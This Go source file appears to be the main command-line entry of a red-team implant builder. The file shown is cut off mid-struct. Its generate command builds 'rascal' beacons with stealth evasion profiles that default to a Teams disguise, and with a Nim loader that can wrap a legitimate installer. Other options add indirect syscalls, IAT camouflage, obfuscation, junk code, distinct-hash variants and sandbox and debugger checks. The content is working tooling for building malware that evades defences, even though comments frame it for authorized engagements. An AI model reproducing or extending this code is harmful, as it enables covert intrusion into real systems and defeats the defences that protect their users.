package main

import (
	"encoding/base64"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"slices"
	"strconv"
	"strings"
	"time"

	"internal/sync-mesh/pkg/banner"
	"internal/sync-mesh/pkg/canary"
	"internal/sync-mesh/pkg/capset"
	"internal/sync-mesh/pkg/evasion"
)

const version = "1.1.0"

func main() {
	banner.Print()
	if len(os.Args) < 2 {
		printUsage()
		os.Exit(1)
	}

	switch os.Args[1] {
	case "generate":
		cmdGenerate()
	case "keygen":
		cmdKeygen()
	case "ovl-identity":
		cmdOvlIdentity()
	case "list":
		cmdList()
	case "armory":
		cmdArmory()
	case "engagement", "eng":
		cmdEngagement()
	case "report":
		cmdReport()
	case "stage":
		cmdStage()
	case "bandit":
		cmdBandit()
	case "capmod":
		cmdCapmod()
	case "corecfg":
		cmdCorecfg()
	case "smb-serve":
		cmdSMBServe()
	case "detect":
		cmdDetect()
	case "profiles", "capsets":
		fmt.Print(capset.ProfileSummary())
	case "preflight":
		cmdPreflight()
	case "rust-probe-build":
		cmdRustProbe()
	case "version":
		cmdVersion()
	case "help", "-h", "--help":
		printUsage()
	default:
		fmt.Fprintf(os.Stderr, "unknown command: %s\n\n", os.Args[1])
		printUsage()
		os.Exit(1)
	}
}

// defaultProfileName is the evasion profile baked into a stageless rascal when
// `--profile` is not given, so a fresh beacon is stealthy out of the box. Teams
// cover mirrors the pkg/loaderpack Teams dropper disguise for an end-to-end cover
// story. Override with `--profile <name|file>`; disable with `--profile none`.
const defaultProfileName = "teams-stealth"

// resolveProfile turns a --profile value into raw YAML bytes + the parsed
// profile. The value is first tried as a built-in profile name (pkg/evasion);
// if it is not a known name it is treated as a path to a YAML file. Built-in
// names win over an identically-named file on disk.
func resolveProfile(source string) ([]byte, *evasion.Profile, error) {
	if prof, err := evasion.Get(source); err == nil {
		raw, err := prof.EncodeYAML()
		if err != nil {
			return nil, nil, fmt.Errorf("encode built-in profile %q: %w", source, err)
		}
		return raw, prof, nil
	}
	raw, err := os.ReadFile(source)
	if err != nil {
		return nil, nil, fmt.Errorf("%q is neither a built-in profile name (available: %v) nor a readable file: %w", source, evasion.Names(), err)
	}
	prof, err := evasion.DecodeProfileYAML(raw)
	if err != nil {
		return nil, nil, err
	}
	return raw, prof, nil
}

func cmdGenerate() {
	var (
		targetOS         string
		targetArch       string
		pubKey           string
		outPath          string
		variants         = 1
		doMutate         bool
		mutateGoal       string // "" = fingerprint-removal, the historical default
		iatCamo          string // "" = measured default band, "off" = none, or a count
		doGarble         bool
		doGarbleLiterals bool
		doJunkCode       bool
		mode             = modeStageless
		payloadURL       string
		keyURL           string
		argv0            string
		kdfSalt          string
		teamsPoll        string
		appBundle        bool
		appName          string
		bundleID         string
		appAgent         bool
		profilePath      string

		// Capability profile (kitgen/profiles.go): --capset selects a named set,
		// --caps an explicit allowlist. Named --capset (not --profile) because
		// --profile is taken by the malleable-C2 evasion profile.
		capSet  string
		capList string

		// canary (burn-tripwire) bake. Any --canary* flag arms the runtime self-check
		// or plants a token; assembled into buildtag.CanaryTokensB64. Secret-free.
		canReaction   string
		canInterval   int
		canSandbox    bool
		canDebugger   bool
		canDoH        bool
		canOutOfScope bool
		canHoneyfiles []string
		canDNS        []string
		canHTTP       []string

		// nim-loader mode.
		loaderDisguise string
		loaderKey      string
		loaderSidecar  bool
		loaderProcName string // override dropped rascal-image name (default: profile)
		loaderDataName string // override on-disk disguised-blob filename (default: profile)
		rascalDropDir  string // drop the rascal here instead of %TEMP%

		// nim-loader ML-metadata / syscall hardening (all opt-in).
		loaderStrObf           bool
		loaderCamouflage       bool
		loaderCamouflageMask   int // 0 = fresh random mask per build
		loaderIndirectSyscalls bool
		loaderHarden           bool // convenience: enable strobf + camouflage + indirect syscalls

		// nim-loader installer wrapper mode (blueprint C1).
		installerMode    string
		installerBinary  string
		installerName    string
		installerArgs    string
		installerDropDir string
		installerHidden  bool
		installerWait    bool
		rascalFirst      bool
		rascalDelay      string // duration string (e.g. "5s"); parsed to ms
		rascalGate       bool

		// Transport bake (kitgen/transport.go): --transport, --ovl-*,
		// --ratatoskr and the five --rly-*.
		transport transportBake
	)

	// Simple flag parsing for the generate subcommand.
	args := os.Args[2:]
	// Permutation's control-flow junk is ON unless explicitly opted out. Decided
	// here from the raw argv rather than in the switch below, so the default is
	// a testable pure function (junkCodeFromArgs, kitgen/permute.go) instead of
	// a field initialiser inside an 890-line function.
	doJunkCode, _ = junkCodeFromArgs(args)
	for i := 0; i < len(args); i++ {
		switch args[i] {
		case "--os":
			i++
			if i < len(args) {
				targetOS = args[i]
			}
		case "--arch":
			i++
			if i < len(args) {
				targetArch = args[i]
			}
		case "--key":
			i++
			if i < len(args) {
				pubKey = args[i]
			}
		case "--out":
			i++
			if i < len(args) {
				outPath = args[i]
			}
		case "--mode":
			i++
			if i < len(args) {
				mode = args[i]
			}
		case "--payload-url":
			i++
			if i < len(args) {
				payloadURL = args[i]
			}
		case "--key-url":
			i++
			if i < len(args) {
				keyURL = args[i]
			}
		case "--argv0":
			i++
			if i < len(args) {
				argv0 = args[i]
			}
		case "--kdf-salt":
			i++
			if i < len(args) {
				kdfSalt = args[i]
			}
		case "--teams-poll":
			i++
			if i < len(args) {
				teamsPoll = args[i]
			}
		case "--capset":
			i++
			if i < len(args) {
				capSet = args[i]
			}
		case "--caps":
			i++
			if i < len(args) {
				capList = args[i]
			}
		case "--profile":
			i++
			if i < len(args) {
				profilePath = args[i]
			}
		case "--loader-disguise":
			i++
			if i < len(args) {
				loaderDisguise = args[i]
			}
		case "--loader-key":
			i++
			if i < len(args) {
				loaderKey = args[i]
			}
		case "--loader-sidecar":
			loaderSidecar = true
		case "--loader-proc-name":
			i++
			if i < len(args) {
				loaderProcName = args[i]
			}
		case "--loader-data-name":
			i++
			if i < len(args) {
				loaderDataName = args[i]
			}
		case "--rascal-drop-dir":
			i++
			if i < len(args) {
				rascalDropDir = args[i]
			}
		case "--loader-strobf":
			loaderStrObf = true
		case "--loader-iat-camouflage":
			loaderCamouflage = true
		case "--loader-camouflage-mask":
			i++
			if i < len(args) {
				if v, err := strconv.Atoi(args[i]); err == nil {
					loaderCamouflageMask = v
				}
			}
		case "--loader-indirect-syscalls":
			loaderIndirectSyscalls = true
		case "--loader-harden":
			loaderHarden = true
		case "--installer-mode":
			i++
			if i < len(args) {
				installerMode = args[i]
			}
		case "--installer-binary":
			i++
			if i < len(args) {
				installerBinary = args[i]
			}
		case "--installer-name":
			i++
			if i < len(args) {
				installerName = args[i]
			}
		case "--installer-args":
			i++
			if i < len(args) {
				installerArgs = args[i]
			}
		case "--installer-drop-dir":
			i++
			if i < len(args) {
				installerDropDir = args[i]
			}
		case "--installer-hidden":
			installerHidden = true
		case "--installer-wait":
			installerWait = true
		case "--rascal-first":
			rascalFirst = true
		case "--rascal-delay":
			i++
			if i < len(args) {
				rascalDelay = args[i]
			}
		case "--rascal-gate":
			rascalGate = true
		case "--variants":
			i++
			if i < len(args) {
				n, err := strconv.Atoi(args[i])
				if err != nil || n < 1 {
					fmt.Fprintf(os.Stderr, "error: --variants must be a positive integer\n")
					os.Exit(1)
				}
				variants = n
			}
		case "--mutate":
			// Bare --mutate keeps meaning fingerprint-removal. Deliberately NOT
			// switched to the conformity goal: that would hand different bytes
			// back under an unchanged flag, which is the mistake the -ml rename
			// exists to avoid. The builder prints which goal ran and what the
			// alternative is.
			doMutate = true
		case "--mutate=fingerprint":
			doMutate, mutateGoal = true, "fingerprint"
		case "--mutate=conform", "--mutate=conformity":
			doMutate, mutateGoal = true, "conform"
		case "--garble-literals":
			doGarble = true
			doGarbleLiterals = true
		case "--garble":
			doGarble = true
		case "--iat-camouflage":
			i++
			if i < len(args) {
				iatCamo = args[i]
			}
		// NOTE: --junk-code and --no-junk-code have no arm here on purpose. They
		// are consumed by junkCodeFromArgs above and accepted by the default
		// arm via isJunkCodeFlag, so there is exactly ONE place that knows
		// their names (kitgen/permute.go). A dedicated arm here was a second
		// place, and deleting it made every test stay green while the flags
		// became "unknown flag" — the defect a reviewer found.
		case "--app-bundle":
			appBundle = true
		case "--app-name":
			i++
			if i < len(args) {
				appName = args[i]
			}
		case "--bundle-id":
			i++
			if i < len(args) {
				bundleID = args[i]
			}
		case "--app-agent":
			appAgent = true
		case "--canary":
			// Convenience: arm the mesh-native self-check with safe defaults
			// (sandbox + debugger). Refine/extend with the granular flags below.
			canSandbox = true
			canDebugger = true
		case "--canary-react":
			i++
			if i < len(args) {
				canReaction = args[i]
			}
		case "--canary-interval":
			i++
			if i < len(args) {
				if v, err := strconv.Atoi(args[i]); err == nil {
					canInterval = v
				}
			}
		case "--canary-sandbox":
			canSandbox = true
		case "--canary-debugger":
			canDebugger = true
		case "--canary-doh":
			canDoH = true
		case "--canary-out-of-scope":
			canOutOfScope = true
		case "--canary-honeyfile":
			i++
			if i < len(args) {
				canHoneyfiles = append(canHoneyfiles, args[i])
			}
		case "--canary-dns":
			i++
			if i < len(args) {
				canDNS = append(canDNS, args[i])
			}
		case "--canary-http":
			i++
			if i < len(args) {
				canHTTP = append(canHTTP, args[i])
			}
		case "--transport", "--ovl-peer", "--ovl-listen", "--ovl-allow", "--ratatoskr",
			"--rly-host", "--rly-lifetime", "--rly-idle", "--rly-signal", "--rly-anytime":
			next, _, err := takeTransportFlag(args, i, &transport)
			if err != nil {
				fmt.Fprintf(os.Stderr, "error: %v\n", err)
				os.Exit(1)
			}
			i = next
		case "--help", "-h":
			printGenerateUsage()
			return
		default:
			if isJunkCodeFlag(args[i]) {
				continue // consumed by junkCodeFromArgs
			}
			fmt.Fprintf(os.Stderr, "unknown flag: %s\n", args[i])
			printGenerateUsage()
			os.Exit(1)
		}
	}

	// Validate required flags.
	if targetOS == "" || targetArch == "" {
		fmt.Fprintln(os.Stderr, "error: --os and --arch are required")
		printGenerateUsage()
		os.Exit(1)
	}

	// Mode-3 (shellcode) is still not BUILT by kitgen: it is a PIC C stub that
	// needs zig + objcopy (not the Go toolchain) and is unverified at runtime. Its
	// loader and the payload bake (cmd/stubpack) both exist now — do not pretend to
	// build it, but point at the real tooling instead of calling the whole mode a gap.
	if mode == modeShellcode {
		fmt.Fprintln(os.Stderr, "error: --mode shellcode is not built by kitgen (PIC C stub; needs zig + objcopy).")
		fmt.Fprintln(os.Stderr, "       Build:  cd stub-src/shellcode && ./build.sh")
		fmt.Fprintln(os.Stderr, "       Bake:   PAYLOAD=/path/to/rascal.exe ./build.sh pack  (or go run ./cmd/stubpack)")
		fmt.Fprintln(os.Stderr, "       Source, limits and the remaining HTTPS/runtime gaps: stub-src/shellcode/README.md")
		os.Exit(1)
	}
	if mode != modeStageless && mode != modeStaged && mode != modeNimLoader {
		fmt.Fprintf(os.Stderr, "error: unknown --mode %q (stageless|staged|nim-loader|shellcode)\n", mode)
		os.Exit(1)
	}

	// nim-loader wraps a stageless rascal in a native Nim PE (build-host needs nim +
	// mingw); the loader executes a Windows PE, so it is windows/amd64 only. Fail
	// early here with clear UX; builder.go re-checks + verifies the toolchains.
	if mode == modeNimLoader && (targetOS != "windows" || targetArch != "amd64") {
		fmt.Fprintf(os.Stderr, "error: --mode nim-loader targets windows/amd64 only (got %s/%s)\n", targetOS, targetArch)
		os.Exit(1)
	}
	// --loader-harden is the convenience switch for the three ML/syscall knobs.
	if loaderHarden {
		loaderStrObf = true
		loaderCamouflage = true
		loaderIndirectSyscalls = true
	}
	// The --loader-* flags only mean something for nim-loader; warn (don't fail) so
	// a stray flag can't silently look effective.
	if mode != modeNimLoader && (loaderDisguise != "" || loaderKey != "" || loaderSidecar ||
		loaderProcName != "" || loaderDataName != "" || rascalDropDir != "" ||
		loaderStrObf || loaderCamouflage || loaderIndirectSyscalls || loaderCamouflageMask != 0) {
		fmt.Fprintln(os.Stderr, "[!] --loader-* flags (disguise/key/sidecar/proc-name/data-name/rascal-drop-dir/strobf/iat-camouflage/indirect-syscalls) are ignored unless --mode nim-loader")
	}
	// These all become nim `-d:` string defines; a single quote would corrupt the
	// define parse (same tokenizer caveat across every baked define).
	for _, g := range []struct{ flag, val string }{
		{"--loader-key", loaderKey},
		{"--loader-proc-name", loaderProcName},
		{"--loader-data-name", loaderDataName},
		{"--rascal-drop-dir", rascalDropDir},
	} {
		if strings.ContainsAny(g.val, "'") {
			fmt.Fprintf(os.Stderr, "error: %s must not contain a single quote\n", g.flag)
			os.Exit(1)
		}
	}

	// Installer wrapper mode (blueprint C1). Scope-gated / default-deny: it only
	// engages on an explicit --installer-mode wrap, needs nim-loader + an operator-
	// supplied installer, and the framework never ships/downloads one itself.
	if installerMode != installerModeOff && installerMode != installerModeWrap {
		fmt.Fprintf(os.Stderr, "error: unknown --installer-mode %q (off|wrap)\n", installerMode)
		os.Exit(1)
	}
	if installerMode == installerModeWrap {
		if mode != modeNimLoader {
			fmt.Fprintln(os.Stderr, "error: --installer-mode wrap requires --mode nim-loader")
			os.Exit(1)
		}
		if installerBinary == "" {
			fmt.Fprintln(os.Stderr, "error: --installer-mode wrap requires --installer-binary <path> (your own authorized installer; the framework ships none)")
			os.Exit(1)
		}
		if _, err := os.Stat(installerBinary); err != nil {
			fmt.Fprintf(os.Stderr, "error: --installer-binary %q: %v\n", installerBinary, err)
			os.Exit(1)
		}
		// installerName becomes a nim `-d:installerName:` define and the dropped
		// on-disk filename; a single quote breaks the define parse.
		if strings.ContainsAny(installerName, "'") {
			fmt.Fprintln(os.Stderr, "error: --installer-name must not contain a single quote")
			os.Exit(1)
		}
	} else if installerBinary != "" || installerName != "" {
		fmt.Fprintln(os.Stderr, "[!] --installer-binary/--installer-name are ignored unless --installer-mode wrap")
	}

	// Wrapper knobs (--installer-args/--installer-drop-dir/--installer-hidden/
	// --installer-wait/--rascal-first/--rascal-delay/--rascal-gate). All only mean
	// something in wrap mode; validate the value shapes and resolve the two
	// order-vs-gate contradictions here so builder.go/nim never see a bad combo.
	rascalDelayMs := 0
	anyWrapKnob := installerArgs != "" || installerDropDir != "" || installerHidden ||
		installerWait || rascalFirst || rascalDelay != "" || rascalGate
	if installerMode != installerModeWrap {
		if anyWrapKnob {
			fmt.Fprintln(os.Stderr, "[!] --installer-args/--installer-drop-dir/--installer-hidden/--installer-wait/--rascal-first/--rascal-delay/--rascal-gate are ignored unless --installer-mode wrap")
		}
	} else {
		// installerArgs + installerDropDir become nim `-d:` string defines; a single
		// quote would corrupt the define parse (same tokenizer caveat as rc4key).
		if strings.ContainsAny(installerArgs, "'") {
			fmt.Fprintln(os.Stderr, "error: --installer-args must not contain a single quote")
			os.Exit(1)
		}
		if strings.ContainsAny(installerDropDir, "'") {
			fmt.Fprintln(os.Stderr, "error: --installer-drop-dir must not contain a single quote")
			os.Exit(1)
		}
		// --rascal-delay is a Go duration string (e.g. 3s, 500ms); bake it as ms.
		if rascalDelay != "" {
			d, err := time.ParseDuration(rascalDelay)
			if err != nil {
				fmt.Fprintf(os.Stderr, "error: --rascal-delay %q is not a valid duration (e.g. 3s, 500ms)\n", rascalDelay)
				os.Exit(1)
			}
			if d < 0 {
				fmt.Fprintln(os.Stderr, "error: --rascal-delay must not be negative")
				os.Exit(1)
			}
			rascalDelayMs = int(d.Milliseconds())
		}
		// --rascal-gate (start the rascal ONLY if the installer exits 0) can only be
		// evaluated if the installer ran first AND we waited for its exit code. It is
		// therefore incompatible with --rascal-first, and it implies --installer-wait.
		if rascalGate && rascalFirst {
			fmt.Fprintln(os.Stderr, "error: --rascal-gate is incompatible with --rascal-first (the gate reads the installer's exit code, so the installer must run and finish first)")
			os.Exit(1)
		}
		if rascalGate && !installerWait {
			fmt.Fprintln(os.Stderr, "[i] --rascal-gate implies --installer-wait (the loader must wait for the installer's exit code to gate on it).")
		}
	}

	// A per-deployment KDF salt is baked via -ldflags -X; a single quote would
	// corrupt the linker's -X parse (same tokenizer caveat as the staged values).
	if strings.ContainsAny(kdfSalt, "'") {
		fmt.Fprintln(os.Stderr, "error: --kdf-salt must not contain a single quote")
		os.Exit(1)
	}

	// --teams-poll bakes the covert Teams-log poll interval into the rascal
	// (main.teamsPollDefault). Validate it parses as a Go duration so a typo
	// fails at build, not silently at runtime. Only meaningful for the stageless
	// rascal (the staged stub carries no rascal flags).
	if teamsPoll != "" {
		if _, err := time.ParseDuration(teamsPoll); err != nil {
			fmt.Fprintf(os.Stderr, "error: --teams-poll %q is not a valid duration (e.g. 2s, 500ms)\n", teamsPoll)
			os.Exit(1)
		}
		if strings.ContainsAny(teamsPoll, "'") {
			fmt.Fprintln(os.Stderr, "error: --teams-poll must not contain a single quote")
			os.Exit(1)
		}
		if mode == modeStaged {
			fmt.Fprintln(os.Stderr, "[!] --teams-poll is ignored for --mode staged: the interval belongs to the full rascal payload, not the stub.")
		}
	}

	// The transport bake. --ratatoskr is expanded first so the profile it names
	// is resolved, linted and reconciled like an explicit --profile. Staged
	// builds the stub, which carries no rascal flags.
	if mode == modeStaged {
		if transport != (transportBake{}) {
			fmt.Fprintln(os.Stderr, "[!] --transport/--ovl-*/--rly-*/--ratatoskr are ignored for --mode staged: the transport belongs to the full rascal payload, not the stub.")
		}
		transport = transportBake{}
	}
	if err := transport.applyRatatoskr(&profilePath); err != nil {
		fmt.Fprintf(os.Stderr, "error: %v\n", err)
		os.Exit(1)
	}
	if err := transport.validate(); err != nil {
		fmt.Fprintf(os.Stderr, "error: %v\n", err)
		os.Exit(1)
	}

	// --profile shapes the stageless rascal's malleable-C2 identity/timing/
	// disguise/keying, baked as base64 YAML into main.profileDefaultB64 so the
	// implant needs NO on-target -profile flag. The value may be a built-in
	// profile NAME (see pkg/evasion) OR a path to a YAML file. If omitted we bake
	// the default profile (defaultProfileName) so a fresh beacon is stealthy out
	// of the box; pass `--profile none` to bake nothing (rascal falls back to its
	// compiled-in defaults — the right choice for detection-rule authoring).
	// Ignored in staged mode (the stub carries no rascal config).
	var profileB64 string
	// canaryKeying carries the resolved profile's environmental-keying constraints so
	// a --canary-out-of-scope trip reuses the exact rules the build was keyed with.
	var canaryKeying *evasion.KeyingConfig
	// profileTransport is the baked profile's own transport, which the rascal
	// runs in preference to the baked --transport.
	var profileTransport string
	if mode == modeStaged {
		if profilePath != "" {
			fmt.Fprintln(os.Stderr, "[!] --profile is ignored for --mode staged: the profile belongs to the full rascal payload, not the stub.")
		}
	} else {
		source := profilePath
		switch source {
		case "none", "off":
			fmt.Fprintln(os.Stderr, "[*] --profile none: baking no evasion profile (rascal uses its compiled-in defaults).")
			source = ""
		case "":
			source = defaultProfileName
			fmt.Fprintf(os.Stderr, "[*] no --profile given: baking default evasion profile %q (override with --profile <name|file.yaml>, disable with --profile none).\n", defaultProfileName)
		}
		if source != "" {
			raw, prof, err := resolveProfile(source)
			if err != nil {
				fmt.Fprintf(os.Stderr, "error: --profile: %v\n", err)
				os.Exit(1)
			}
			if err := transport.reconcile(prof.Network.Transport); err != nil {
				fmt.Fprintf(os.Stderr, "error: %v\n", err)
				os.Exit(1)
			}
			// The same check for the five relay settings: the profile fills
			// each rascal flag the on-target command line did not pass, and a
			// bake is only that flag's default — so a profile that carries its
			// own value runs instead of the bake.
			if err := transport.reconcileRly(prof.Network); err != nil {
				fmt.Fprintf(os.Stderr, "error: %v\n", err)
				os.Exit(1)
			}
			profileTransport = prof.Network.Transport
			// Linted as the rascal will run it: under the baked transport, so a
			// profile refused there (e.g. tls_mimic_sni under ovl) fails here.
			effNet := transport.effectiveNetwork(prof.Network)
			for _, f := range effNet.Lint() {
				switch f.Severity {
				case evasion.LintError:
					fmt.Fprintf(os.Stderr, "error: --profile lint [%s] %s: %s\n", f.Severity, f.Field, f.Message)
					os.Exit(1)
				case evasion.LintWarn:
					fmt.Fprintf(os.Stderr, "[!] --profile lint [%s] %s: %s\n", f.Severity, f.Field, f.Message)
				}
			}
			// Honesty: name the knobs that are NOT fully active on THIS target, so a
			// stealth-named default (e.g. a Windows profile on a linux build) is
			// never mistaken for stealth everywhere.
			if gaps := prof.RestGaps(targetOS); len(gaps) > 0 {
				fmt.Fprintf(os.Stderr, "[i] profile %q rest-gaps on %s/%s (knob set here, not fully active on target):\n", prof.Name, targetOS, targetArch)
				for _, g := range gaps {
					fmt.Fprintf(os.Stderr, "      - %s\n", g)
				}
			}
			profileB64 = base64.StdEncoding.EncodeToString(raw)
			k := prof.Keying
			canaryKeying = &k

			// A profile can carry nim-loader build-time hardening (LoaderConfig).
			// Apply it as DEFAULTS — an explicit CLI flag still wins (OR for the
			// booleans; the CLI mask wins if non-zero). Only meaningful for the
			// nim-loader mode; inert otherwise (fields go unused).
			if mode == modeNimLoader {
				loaderStrObf = loaderStrObf || prof.Loader.StrObf
				loaderCamouflage = loaderCamouflage || prof.Loader.IATCamouflage
				loaderIndirectSyscalls = loaderIndirectSyscalls || prof.Loader.IndirectSyscalls
				if loaderCamouflageMask == 0 {
					loaderCamouflageMask = prof.Loader.CamouflageMask
				}
			}
		}
	}

	var stagePSK string
	if mode == modeStaged {
		// Staged: bake the fetch config into cmd/stub. Secrets come from the
		// environment, never argv.
		if payloadURL == "" || keyURL == "" {
			fmt.Fprintln(os.Stderr, "error: --mode staged requires --payload-url and --key-url")
			printGenerateUsage()
			os.Exit(1)
		}
		stagePSK = os.Getenv("MESH_PSK")
		if stagePSK == "" {
			fmt.Fprintln(os.Stderr, "error: --mode staged requires $MESH_PSK in the environment (never on argv)")
			os.Exit(1)
		}
		// -ldflags values are not shell-escaped by the Go linker's tokenizer; a
		// single quote in a baked value would corrupt the -X parse. Fail fast.
		for _, v := range []string{payloadURL, keyURL, argv0, stagePSK} {
			if strings.ContainsAny(v, "'") {
				fmt.Fprintln(os.Stderr, "error: staged payload-url/key-url/argv0/$MESH_PSK must not contain a single quote")
				os.Exit(1)
			}
		}
		if pubKey != "" {
			fmt.Fprintln(os.Stderr, "[!] --key is ignored for --mode staged: the stub verifies nothing;")
			fmt.Fprintln(os.Stderr, "    the signing key belongs to the full rascal payload (built separately).")
		}
	} else if pubKey == "" {
		// Stageless with no key provided: auto-generate a keypair.
		kp, err := GenerateKeyPair()
		if err != nil {
			fmt.Fprintf(os.Stderr, "error: %v\n", err)
			os.Exit(1)
		}
		pubKey = kp.PublicKey
		PrintKeyPair(kp)
		fmt.Println("[!] SAVE your private key — if you lose it, you lose control of every rascal built with this key.")
		fmt.Println()
	}

	// Canary (burn-tripwire) bake. Assemble the operator's --canary* flags into a
	// canary.Config and base64-encode it for buildtag.CanaryTokensB64. Only meaningful
	// for the full rascal (stageless / nim-loader); the staged stub carries no rascal
	// config, so warn rather than silently look effective.
	var canaryB64 string
	canSpec := canary.BuildSpec{
		Reaction:    canReaction,
		IntervalSec: canInterval,
		Sandbox:     canSandbox,
		Debugger:    canDebugger,
		DoH:         canDoH,
		OutOfScope:  canOutOfScope,
		Honeyfiles:  canHoneyfiles,
		DNS:         canDNS,
		HTTP:        canHTTP,
	}
	anyCanary := canSandbox || canDebugger || canDoH || canOutOfScope ||
		len(canHoneyfiles) > 0 || len(canDNS) > 0 || len(canHTTP) > 0 || canReaction != ""
	if anyCanary {
		if mode == modeStaged {
			fmt.Fprintln(os.Stderr, "[!] --canary* flags are ignored for --mode staged: burn tripwires belong to the full rascal payload, not the stub.")
		} else {
			buildID, err := canary.MintBuildID()
			if err != nil {
				fmt.Fprintf(os.Stderr, "error: canary: %v\n", err)
				os.Exit(1)
			}
			canCfg, err := canSpec.Assemble(buildID, canaryKeying)
			if err != nil {
				fmt.Fprintf(os.Stderr, "error: --canary: %v\n", err)
				os.Exit(1)
			}
			if canOutOfScope && !canCfg.SelfCheck.OutOfScope {
				fmt.Fprintln(os.Stderr, "[!] --canary-out-of-scope ignored: no environmental keying in the baked profile (set keying via --profile or pass --canary-out-of-scope with a keyed profile).")
			}
			if canCfg.Enabled() {
				b64, err := canCfg.EncodeB64()
				if err != nil {
					fmt.Fprintf(os.Stderr, "error: canary encode: %v\n", err)
					os.Exit(1)
				}
				canaryB64 = b64
				fmt.Fprintf(os.Stderr, "[*] burn tripwires armed: build=%s reaction=%s tokens=%d checks=%s\n",
					canCfg.BuildID, canCfg.Reaction.String(), len(canCfg.Tokens), canarySummary(canCfg))
				fmt.Fprintln(os.Stderr, "    (record this build id — a trip on the mesh alarm plane carries it back to you)")
			} else {
				fmt.Fprintln(os.Stderr, "[!] --canary* flags armed nothing (out-of-scope needs keying; other checks were off) — no tripwires baked.")
			}
		}
	}

	// Capability profile → negative build tags + the Caps stamp (kitgen/profiles.go).
	// Resolved once, before any build: an unknown name is a hard error, never a
	// silent fallback to a full implant.
	capProfileName := capSet
	var capTags []string
	var capsStamp string
	if capList != "" {
		if capSet != "" {
			fmt.Fprintln(os.Stderr, "[✗] use either --capset or --caps, not both")
			os.Exit(1)
		}
		capProfileName = "custom"
		var err error
		capTags, capsStamp, err = capset.ResolveCaps(capList)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[✗] %v\n", err)
			os.Exit(1)
		}
	} else if capSet != "" {
		var err error
		capTags, capsStamp, err = capset.ResolveProfile(capSet)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[✗] %v\n", err)
			os.Exit(1)
		}
	}
	if capsStamp != "" {
		fmt.Printf("[*] Capability profile: %s (caps: %s)\n", capProfileName, capsStamp)
		fmt.Printf("    tags: -tags %s\n", strings.Join(capTags, ","))
	}

	// The transport's own lint when no profile is baked (with a profile it is
	// linted together with it above), and the build tag an overlay or a relay
	// transport needs.
	if transport.Transport != "" && profileB64 == "" {
		effNet := transport.effectiveNetwork(evasion.NetworkConfig{})
		for _, f := range effNet.Lint() {
			switch f.Severity {
			case evasion.LintError:
				fmt.Fprintf(os.Stderr, "error: --transport lint [%s] %s: %s\n", f.Severity, f.Field, f.Message)
				os.Exit(1)
			case evasion.LintWarn:
				fmt.Fprintf(os.Stderr, "[!] --transport lint [%s] %s: %s\n", f.Severity, f.Field, f.Message)
			}
		}
	}
	buildTags := meshTags(capTags, transport, profileTransport)
	if slices.Contains(buildTags, meshAltTag) || slices.Contains(buildTags, relayAltTag) {
		t := transport.Transport
		if t == "" {
			t = normTransport(profileTransport) + " (from the profile)"
		}
		fmt.Printf("[*] Transport: %s (tags: %s) — the rascal needs -psk / $MESH_PSK to start it\n", t, strings.Join(buildTags, ","))
	} else if transport.Transport != "" {
		fmt.Printf("[*] Transport: %s\n", transport.Transport)
	}

	// Default output path.
	if outPath == "" {
		stem := "rascal"
		switch mode {
		case modeStaged:
			stem = "stub"
		case modeNimLoader:
			stem = "rd_loader"
		}
		outPath = fmt.Sprintf("%s-%s-%s", stem, targetOS, targetArch)
		if targetOS == "windows" {
			outPath += ".exe"
		}
	}

	// Multi-variant generation (Module I): each build re-runs the binary
	// permutation pass, so every variant has a distinct hash. Sign any of them
	// with `controller morph-sign` and hot-swap a live implant via `morph`.
	if variants == 1 {
		cfg := &BuildConfig{
			OS:                     targetOS,
			Arch:                   targetArch,
			PublicKey:              pubKey,
			Profile:                capProfileName,
			Caps:                   capsStamp,
			BuildTags:              buildTags,
			Transport:              transport.Transport,
			YggPeers:               transport.Peers,
			YggListen:              transport.Listen,
			YggAllow:               transport.Allow,
			RlyHost:                transport.RlyHost,
			RlyLifetime:            transport.RlyLifetime,
			RlyIdle:                transport.RlyIdle,
			RlySignal:              transport.RlySignal,
			RlyAnytime:             transport.RlyAnytime,
			OutputPath:             outPath,
			Mutate:                 doMutate,
			MutateGoal:             mutateGoal,
			IATCamouflage:          iatCamo,
			Garble:                 doGarble,
			GarbleLiterals:         doGarbleLiterals,
			JunkCode:               doJunkCode,
			Mode:                   mode,
			StagePayloadURL:        payloadURL,
			StageKeyURL:            keyURL,
			StageArgv0:             argv0,
			StagePSK:               stagePSK,
			KDFSalt:                kdfSalt,
			TeamsPoll:              teamsPoll,
			ProfileB64:             profileB64,
			CanaryB64:              canaryB64,
			AppBundle:              appBundle,
			AppName:                appName,
			BundleID:               bundleID,
			AppAgent:               appAgent,
			LoaderDisguise:         loaderDisguise,
			LoaderKey:              loaderKey,
			LoaderSidecar:          loaderSidecar,
			LoaderProcName:         loaderProcName,
			LoaderDataName:         loaderDataName,
			RascalDropDir:          rascalDropDir,
			LoaderStrObf:           loaderStrObf,
			LoaderCamouflage:       loaderCamouflage,
			LoaderCamouflageMask:   loaderCamouflageMask,
			LoaderIndirectSyscalls: loaderIndirectSyscalls,
			InstallerMode:          installerMode,
			InstallerBinary:        installerBinary,
			InstallerName:          installerName,
			InstallerArgs:          installerArgs,
			InstallerDropDir:       installerDropDir,
			InstallerHidden:        installerHidden,
			InstallerWait:          installerWait,
			RascalFirst:            rascalFirst,
			RascalDelayMs:          rascalDelayMs,
			RascalGate:             rascalGate,
		}
		if err := Build(cfg); err != nil {
			fmt.Fprintf(os.Stderr, "\n[✗] %v\n", err)
			os.Exit(1)
		}
		return
	}

	fmt.Printf("[*] Generating %d distinct-hash variants...\n\n", variants)
	for v := 1; v <= variants; v++ {
		out := variantPath(outPath, v)
		fmt.Printf("[*] Variant %d/%d → %s\n", v, variants, out)
		cfg := &BuildConfig{
			OS:                     targetOS,
			Arch:                   targetArch,
			PublicKey:              pubKey,
			Profile:                capProfileName,
			Caps:                   capsStamp,
			BuildTags:              buildTags,
			Transport:              transport.Transport,
			YggPeers:               transport.Peers,
			YggListen:              transport.Listen,
			YggAllow:               transport.Allow,
			RlyHost:                transport.RlyHost,
			RlyLifetime:            transport.RlyLifetime,
			RlyIdle:                transport.RlyIdle,
			RlySignal:              transport.RlySignal,
			RlyAnytime:             transport.RlyAnytime,
			OutputPath:             out,
			Mutate:                 doMutate,
			MutateGoal:             mutateGoal,
			IATCamouflage:          iatCamo,
			Garble:                 doGarble,
			GarbleLiterals:         doGarbleLiterals,
			JunkCode:               doJunkCode,
			Mode:                   mode,
			StagePayloadURL:        payloadURL,
